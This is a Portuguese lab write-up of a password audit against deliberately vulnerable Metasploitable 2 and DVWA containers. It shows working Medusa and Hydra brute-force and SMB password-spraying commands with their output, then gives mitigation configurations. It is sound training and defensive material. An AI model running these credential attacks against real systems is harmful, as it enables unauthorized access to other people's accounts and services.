# Laboratório de Auditoria de Senhas: Força Bruta com Medusa (FTP, DVWA e SMB)

Projeto prático de auditoria de senhas em ambiente isolado, com Kali Linux, Medusa, Metasploitable 2 e DVWA, executado em contêineres Docker. Os resultados abaixo foram obtidos com a execução dos comandos documentados.

---

## Sumário

1. [Objetivo](#1-objetivo)
2. [Escopo e autorização](#2-escopo-e-autorização)
3. [Ambiente](#3-ambiente)
4. [Preparação](#4-preparação)
5. [Reconhecimento](#5-reconhecimento)
6. [Cenário A: força bruta em FTP](#6-cenário-a-força-bruta-em-ftp)
7. [Cenário B: formulário web (DVWA)](#7-cenário-b-formulário-web-dvwa)
8. [Cenário C: password spraying em SMB](#8-cenário-c-password-spraying-em-smb)
9. [Resumo dos resultados](#9-resumo-dos-resultados)
10. [Problemas encontrados durante o laboratório](#10-problemas-encontrados-durante-o-laboratório)
11. [Recomendações de mitigação](#11-recomendações-de-mitigação)
12. [Conclusões](#12-conclusões)
13. [Estrutura do repositório](#13-estrutura-do-repositório)
14. [Referências](#14-referências)

---

## 1. Objetivo

Demonstrar, em laboratório controlado, como três serviços comuns (FTP, aplicação web e SMB) são vulneráveis a ataques de força bruta e password spraying, usando o **Medusa** a partir do **Kali Linux**, e propor medidas de prevenção para cada caso.

## 2. Escopo e autorização

- Todos os alvos são contêineres criados localmente, em uma rede Docker **interna** (`--internal`), sem rota para a internet nem para a rede doméstica.
- Metasploitable 2 e DVWA são aplicações intencionalmente vulneráveis, usadas em treinamento.
- Nenhum comando deste documento deve ser direcionado a sistemas de terceiros. Atacar serviços sem autorização é crime, inclusive no Brasil (Código Penal, art. 154-A).

## 3. Ambiente

### 3.1 Por que contêineres

A máquina de estudo está com *Secure Boot* ativo, o que impede a instalação de módulos de kernel do VirtualBox. O laboratório foi então montado com Docker, que roda sobre o kernel do host e não depende desses módulos. A topologia lógica é equivalente à de duas VMs em rede host-only.

### 3.2 Topologia

| Contêiner | Imagem | Função | IP | Serviços relevantes |
|---|---|---|---|---|
| `kali` | `kalilinux/kali-rolling` | Atacante | `172.28.0.10` | Medusa 2.3, Nmap 7.993, Hydra, enum4linux, smbclient, ftp |
| `msf2` | `tleemcjr/metasploitable2` | Alvo | `172.28.0.101` | vsftpd 2.3.4 (21), OpenSSH (22), Apache 2.2.8 (80), Samba 3.0.20 (139/445) |
| `dvwa` | `vulnerables/web-dvwa` | Alvo | `172.28.0.102` | DVWA em Apache/PHP, nível de segurança *low* |

Rede:

```bash
docker network create --internal --subnet 172.28.0.0/24 lab-brute
```

A flag `--internal` impede saída para a internet. Para instalar as ferramentas no Kali, o contêiner foi temporariamente conectado à rede `bridge` e desconectado logo depois. A verificação posterior confirmou o bloqueio:

```text
$ curl -sI https://example.com   →  sem resposta (INTERNET_BLOQUEADA)
```

### 3.3 Versões

- Medusa v2.3 (`web-form.mod` 2.1, `ftp.mod` 2.1, `smbnt.mod` 3.0)
- Nmap 7.993
- Hydra (para validação cruzada no DVWA)

## 4. Preparação

### 4.1 Subir os contêineres

```bash
docker run -dit --name msf2 --hostname msf2 --network lab-brute --ip 172.28.0.101 tleemcjr/metasploitable2
docker run -d   --name dvwa --hostname dvwa --network lab-brute --ip 172.28.0.102 vulnerables/web-dvwa
docker run -dit --name kali --hostname kali --network lab-brute --ip 172.28.0.10  kalilinux/kali-rolling bash
```

Observações:

- O Metasploitable 2 precisa de TTY (`-it`). Sem ele, o shell de inicialização encerra e os serviços caem junto com o contêiner.
- Os logs de `/dev/console` que aparecem no boot são ruído da imagem e não afetam os serviços.

### 4.2 Instalar as ferramentas no Kali

```bash
apt-get update
apt-get install -y medusa nmap enum4linux smbclient ftp hydra curl
```

### 4.3 Criar o banco do DVWA

O DVWA exige a criação do banco pela página de setup na primeira execução. Sem isso, o login sempre falha com redirecionamento para `login.php`.

```bash
# obter token e criar o banco via setup.php (create_db)
curl -s -c j.txt -b j.txt http://172.28.0.102/setup.php   # extrai o user_token
curl -s -c j.txt -b j.txt -d "create_db=Create+%2F+Reset+Database&user_token=<TOKEN>" http://172.28.0.102/setup.php
```

### 4.4 Wordlists

Arquivos em [`wordlists/`](wordlists/):

- `users.txt`: 6 usuários (`admin`, `msfadmin`, `user`, `service`, `postgres`, `backup`)
- `passwords.txt`: 9 senhas comuns (`123456`, `password`, `admin`, `msfadmin`, `letmein`, `qwerty`, `password123`, `Summer2026!`, `service`)
- `spray_passwords.txt`: 4 senhas sazonais (`Welcome2026!`, `Inverno2026`, `Empresa@2026`, `Senha123`)

Copiadas para o Kali com `docker cp wordlists/. kali:/lab/`.

## 5. Reconhecimento

```bash
nmap -sV -Pn -p 21,22,23,80,139,445 172.28.0.101
```

Resultado real:

```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp  open  telnet      Linux telnetd
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Os serviços que serão auditados são FTP (21), HTTP (80, com DVWA no alvo 172.28.0.102) e SMB (445).

---

## 6. Cenário A: força bruta em FTP

### 6.1 Comando

```bash
medusa -h 172.28.0.101 -U users.txt -P passwords.txt -M ftp -n 21 -t 4 -f -O ftp_result.txt
```

| Opção | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | listas de usuários e senhas |
| `-M ftp` | módulo FTP |
| `-n 21` | porta |
| `-t 4` | 4 conexões concorrentes |
| `-f` | para ao encontrar uma credencial válida |
| `-O` | grava resultados em arquivo |

### 6.2 Saída

```text
2026-12-16 20:30:34 ACCOUNT CHECK: [ftp] Host: 172.28.0.101 User: admin (1 of 6) Password: password (3 of 9 complete)
...
2026-12-16 20:30:40 ACCOUNT FOUND: [ftp] Host: 172.28.0.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-16 20:30:43 ACCOUNT CHECK: [ftp] Host: 172.28.0.101 User: msfadmin (2 of 6, 2 complete) Password: qwerty (5 of 9 complete)
```

Arquivo `resultados/ftp_result.txt`:

```text
# medusa -h 172.28.0.101 -U users.txt -P passwords.txt -M ftp -n 21 -t 4 -f -O ftp_result.txt
2026-12-16 20:30:40 ACCOUNT FOUND: [ftp] Host: 172.28.0.101 User: msfadmin Password: msfadmin [SUCCESS]
# Medusa has finished (2026-12-16 20:30:43).
```

### 6.3 Validação

```bash
curl -s --max-time 15 -u msfadmin:msfadmin ftp://172.28.0.101/
```

```text
drwxr-xr-x    1 1000     1000           70 Apr 28  2010 vulnerable
```

O login com `msfadmin:msfadmin` foi aceito e a listagem do diretório foi obtida.

### 6.4 Observações

- Com `-t 4`, o Medusa mantém várias conexões em paralelo, e a ordem de tentativas não é determinística. Por isso, o `-f` não interrompe imediatamente as threads já em andamento; algumas tentativas adicionais aparecem depois do acerto.
- A credencial é padrão e está documentada publicamente para a imagem.
- FTP transmite a senha em texto claro. Um atacante na mesma rede poderia capturá-la sem precisar de força bruta.

---

## 7. Cenário B: formulário web (DVWA)

### 7.1 Pré-requisitos

- DVWA com banco criado (seção 4.3).
- Nível de segurança *low*. Confirmado com `GET /security.php`.
- Sessão ativa, obtida com `admin/password` e salva em `j.txt`.

### 7.2 Problema do token CSRF

O DVWA inclui o campo `user_token` no formulário de login. Essa tentativa com POST para `login.php` não é o caminho certo para o módulo de brute force. A página `vulnerabilities/brute/` usa **GET** com `username`, `password` e `Login`, e não exige token nesse módulo.

### 7.3 Tentativa com Medusa (POST, resultado inválido)

```bash
medusa -h 172.28.0.102 -U users.txt -P passwords.txt -M web-form \
  -m FORM:/vulnerabilities/brute/index.php \
  -m "FORM-DATA:post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m "CUSTOM-HEADER:Cookie: PHPSESSID=<SID>; security=low" -t 2 -f
```

Saída (incorreta):

```text
ACCOUNT FOUND: [web-form] Host: 172.28.0.102 User: admin Password: password [SUCCESS]
ACCOUNT FOUND: [web-form] Host: 172.28.0.102 User: admin Password: 123456 [SUCCESS]
```

**Esse resultado é falso positivo.** Com POST, o DVWA ignora a requisição (não lê os campos) e não devolve a mensagem de erro. O Medusa interpreta a ausência de `DENY-SIGNAL` como sucesso e marca qualquer senha. Uma ferramenta de força bruta precisa de um sinal de sucesso ou de falha confiável, e a ausência de mensagem de erro não basta.

### 7.4 Medusa com GET

```bash
medusa -h 172.28.0.102 -U users.txt -P passwords.txt -M web-form \
  -m FORM:/vulnerabilities/brute/index.php \
  -m "FORM-DATA:get?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m "CUSTOM-HEADER:Cookie: PHPSESSID=<SID>; security=low" -t 2 -O dvwa_result.txt
```

Resultado: o Medusa executou as 54 combinações (6 usuários × 9 senhas), mas **não reportou** `admin:password`, embora a requisição direta com `admin/password` retorne `Welcome to the password protected area admin`. Não encontrei a causa exata do comportamento do módulo `web-form` nesta versão; o resultado foi registrado como limitação, sem ajuste forçado.

### 7.5 Validação cruzada com Hydra

```bash
hydra -L users.txt -P passwords.txt -t 2 -f 172.28.0.102 http-get-form \
  "/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:H=Cookie: PHPSESSID=<SID>; security=low:F=Username and/or password incorrect"
```

```text
[80][http-get-form] host: 172.28.0.102   login: admin   password: password
[STATUS] attack finished for 172.28.0.102 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

### 7.6 Validação manual

```bash
curl -s -c j.txt -b j.txt -o /dev/null \
  "http://172.28.0.102/vulnerabilities/brute/index.php?username=admin&password=password&Login=Login"
curl -s -b j.txt "http://172.28.0.102/vulnerabilities/brute/index.php?username=admin&password=password&Login=Login" \
  | grep -io "Welcome[^<]*"
# Welcome to the password protected area admin
```

---

## 8. Cenário C: password spraying em SMB

### 8.1 Enumeração de usuários

```bash
enum4linux -U 172.28.0.101
```

Resultado: **35 contas** listadas via RPC, incluindo contas de sistema (`root`, `daemon`, `bin`, `sshd`, `mysql`), contas de serviço (`postgres`, `proftpd`, `distccd`) e a conta de usuário `user`. A lista completa está em [`resultados/smb_users_enum4linux.txt`](resultados/smb_users_enum4linux.txt).

Para um atacante, contas de sistema com RID alto são um bom alvo de spraying, pois costumam ter senhas herdadas do padrão da imagem.

### 8.2 Password spraying

Uma senha por rodada, contra todos os 35 usuários. Em um ambiente real, convém aguardar um intervalo entre rodadas para não gerar picos de autenticação; neste laboratório as rodadas foram executadas em sequência:

```bash
for senha in 'Welcome2026!' 'Inverno2026' 'Empresa@2026' 'Senha123' 'msfadmin'; do
  medusa -h 172.28.0.101 -U smb_users.txt -p "$senha" -M smbnt -t 1 -O "spray_$senha.txt"
done
```

Resultado:

| Senha testada | Contas testadas | Acessos válidos |
|---|---|---|
| `Welcome2026!` | 35 | 0 |
| `Inverno2026` | 35 | 0 |
| `Empresa@2026` | 35 | 0 |
| `Senha123` | 35 | 0 |
| `msfadmin` | 35 | **1** (`msfadmin`) |

```text
2026-12-16 20:31:29 ACCOUNT FOUND: [smbnt] Host: 172.28.0.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

As quatro senhas sazonais não produziram acesso. A senha `msfadmin`, que é o padrão da imagem, foi a única válida. Isso mostra que a efetividade do spraying depende de a senha escolhida estar no conjunto de senhas comuns da organização, e não de uma lista genérica.

### 8.3 Validação

```bash
smbclient -L //172.28.0.101 -U msfadmin%msfadmin
```

```text
	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	tmp             Disk      oh noes!
	opt             Disk
	IPC$            IPC       IPC Service (msf2 server (Samba 3.0.20-Debian))
	ADMIN$          IPC       IPC Service (msf2 server (Samba 3.0.20-Debian))
	msfadmin        Disk      Home Directories
```

```bash
smbclient //172.28.0.101/tmp -U msfadmin%msfadmin -c "ls"
```

A listagem de `tmp` retornou arquivos e diretórios, confirmando acesso de leitura.

---

## 9. Resumo dos resultados

| Cenário | Serviço | Método | Tentativas | Credencial válida | Validação |
|---|---|---|---|---|---|
| A | FTP (21) | Dicionário, 4 threads, `-f` | 54 combinações possíveis (6 × 9); acerto registrado antes do fim da lista | `msfadmin:msfadmin` | `curl ftp://` lista diretório |
| B | DVWA (80) | Formulário GET, Hydra | 54 combinações | `admin:password` | Login e página protegida via `curl` |
| B | DVWA (80) | Formulário, Medusa `web-form` | — | **Não reportado** (POST gerou falso positivo) | Limitação documentada |
| C | SMB (445) | Spraying, 5 senhas × 35 usuários | 175 | `msfadmin:msfadmin` | `smbclient` lista compartilhamentos e lê `tmp` |

---

## 10. Problemas encontrados durante o laboratório

1. **Falso positivo do `web-form` com POST.** Sem um sinal de falha confiável, o módulo marca todas as combinações como válidas. Sempre validar manualmente os acessos reportados.
2. **Falso negativo do `web-form` com GET.** A credencial correta não foi reportada, apesar de a requisição direta confirmar o acesso. A causa não foi identificada neste laboratório; o Hydra encontrou a combinação correta.
3. **Metasploitable 2 e TTY.** O contêiner encerra sem `-it`.
4. **DVWA sem banco.** O login falha silenciosamente até que o setup seja executado.
5. **Medusa e paralelismo.** Com `-t > 1` e `-f`, as threads em andamento continuam a testar; o número de tentativas registradas é maior que o necessário.

---

## 11. Recomendações de mitigação

### 11.1 FTP (vsftpd)

- Trocar senhas padrão (`msfadmin:msfadmin` é a credencial da imagem e aparece na lista de senhas comuns).
- Substituir FTP por **SFTP** ou **FTPS**, já que o FTP em texto claro expõe credenciais.
- Limitar tentativas com **fail2ban**:

```ini
# /etc/fail2ban/jail.local
[vsftpd]
enabled  = true
port     = ftp,ftp-data,ftps,ftps-data
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 5
findtime = 600
bantime  = 3600
```

### 11.2 Aplicação web (DVWA)

- Limitar requisições por IP e por conta. Exemplo com Nginx:

```nginx
limit_req_zone $binary_remote_addr zone=login:10m rate=5r/m;

location /login.php {
    limit_req zone=login burst=3 nodelay;
    proxy_pass http://backend;
}
```

- Bloquear a conta temporariamente após falhas consecutivas.
- Usar mensagem genérica de erro, sem revelar se o usuário existe.
- Exigir token CSRF por requisição e, após N falhas, CAPTCHA.
- Trocar credenciais padrão (`admin/password`) no primeiro acesso.
- Adicionar MFA em áreas administrativas.
- Não usar o nível *low* fora de laboratório.

### 11.3 SMB (Samba)

- Política de senhas com comprimento mínimo e checagem contra listas de senhas vazadas. As senhas sazonais testadas foram rejeitadas, mas a senha padrão `msfadmin` deu acesso.
- Desativar acesso anônimo e enumeração de usuários:

```ini
# smb.conf
[global]
    server min protocol = SMB2
    restrict anonymous = 2
    map to guest = never
    guest ok = no
```

- Bloquear 139/445 no firewall de borda e restringir o acesso a sub-redes internas.
- Bloqueio de conta com `pam_faillock`:

```ini
# /etc/security/faillock.conf
deny = 5
unlock_time = 900
fail_interval = 900
```

- Monitorar falhas de autenticação distribuídas em muitas contas: é o sinal típico de spraying, que não dispara o bloqueio por conta individual.

### 11.4 Gerais

- Eliminar contas e senhas padrão de imagens e serviços antes de expor qualquer host.
- Segmentar a rede para que serviços administrativos não fiquem acessíveis a toda a rede.
- Centralizar logs de autenticação e criar alertas.
- Validar acessos reportados por ferramentas de força bruta antes de tratá-los como comprometimento, pois o `web-form` produziu falsos positivos.

---

## 12. Conclusões

- Três de três serviços auditados deram acesso com credenciais padrão ou comuns. O que mais pesou foi a **falta de limite de tentativas** e as **credenciais padrão**, não a força bruta em si.
- O password spraying funcionou com uma senha conhecida. A enumeração de usuários via RPC expôs 35 contas, o que mostra por que nomes de conta não devem ser públicos.
- Ferramentas de força bruta precisam de validação. O Medusa, sem sinal de falha confiável, reportou acessos inexistentes; sem ele, deixou de reportar um acesso real.
- Docker permitiu concluir o laboratório onde VirtualBox não era viável, mantendo o isolamento por rede interna.

---

## 13. Estrutura do repositório

```text
dio-brute-force/
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── passwords.txt
│   └── spray_passwords.txt
└── resultados/
    ├── ftp_result.txt
    ├── smb_users_enum4linux.txt
    └── spray_smb_*.txt
```

Capturas de tela não foram incluídas. O laboratório foi executado por linha de comando e as saídas estão transcritas acima.

---

## 14. Referências

- [Kali Linux](https://www.kali.org/)
- [DVWA](https://github.com/digininja/DVWA)
- [Medusa](https://github.com/jmk-foofus/medusa)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [Nmap, manual oficial](https://nmap.org/book/man.html)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
